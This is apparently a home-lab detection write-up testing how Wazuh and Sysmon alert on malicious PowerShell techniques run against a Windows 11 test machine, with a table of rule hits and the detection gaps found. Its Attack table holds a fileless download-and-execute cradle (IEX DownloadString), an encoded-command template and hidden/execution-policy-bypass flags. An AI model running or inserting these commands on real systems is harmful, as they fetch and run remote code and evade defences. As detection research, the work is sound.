# Attack 03 – Suspicious PowerShell Execution

## Objective
Simulate common malicious PowerShell techniques (obfuscation, fileless download, defence evasion)
and assess how precisely Wazuh/Sysmon detect each one.

## Setup
| | |
|---|---|
| Target | WIN11-VICTIM (192.168.151.131) |
| Logging | Sysmon (Event ID 1, process creation) |
| MITRE ATT&CK | T1059.001 PowerShell, T1027 Obfuscated Files, T1105 Ingress Tool Transfer, T1562.001 Impair Defenses |

## Attack
| # | Technique | Command |
|---|---|---|
| a | Base64 encoded command | `powershell.exe -EncodedCommand <base64>` |
| b | Fileless download & execute | `IEX (New-Object Net.WebClient).DownloadString('<url>')` |
| c | Hidden + execution policy bypass | `powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -NoProfile ...` |

## Detection
| Attack | Rule | Description | Level | MITRE |
|---|---|---|---|---|
| Encoded command | 92057 | Powershell executed a base64 encoded command | 12 | T1059.001 (correct) |
| Download & execute | 92027 | Powershell process spawned powershell instance | 4 | – |
| Hidden / bypass | 92027 | Powershell process spawned powershell instance | 4 | – |

Only the encoded command triggered a specific, high-severity rule. The fileless download and the
evasion-flag execution were caught only by a generic low-severity rule.

## Analysis & detection gaps
1. **Under-detection of fileless download:** the `DownloadString` cradle (T1105) — one of the most
   common real-world delivery methods — produced only a generic level 4 alert. No rule recognised the
   download pattern.
2. **Under-detection of evasion flags:** `-WindowStyle Hidden` and `-ExecutionPolicy Bypass`
   (T1562.001) were not specifically flagged, despite being strong indicators of malicious intent.
3. **Correct mapping (for contrast):** rule 92057 correctly maps to T1059.001, unlike the questionable
   mappings seen in Attacks 01 and 02.

These gaps are addressed by a custom rule in Stage 4, which raises a high-severity alert on
`DownloadString`, `Hidden` and `Bypass` in PowerShell command lines.

## Evidence
| Screenshot | Shows |
|---|---|
| `screenshots/07b-powershell-sysmon-alerts.png` | Encoded command alert (rule 92057, level 12) |
| `screenshots/07c-encoded-command-detail.png` | Alert detail – rule 92057, T1059.001 |
| `screenshots/07d-encoded-command-detail.png` | Alert detail – full command line, elevated integrity |
| `screenshots/07e-download-detected.png` | DownloadString caught only by generic rule 92027 (level 4) |
| `screenshots/07f-hidden-detected.png` | Hidden/bypass caught only by generic rule 92027 (level 4) |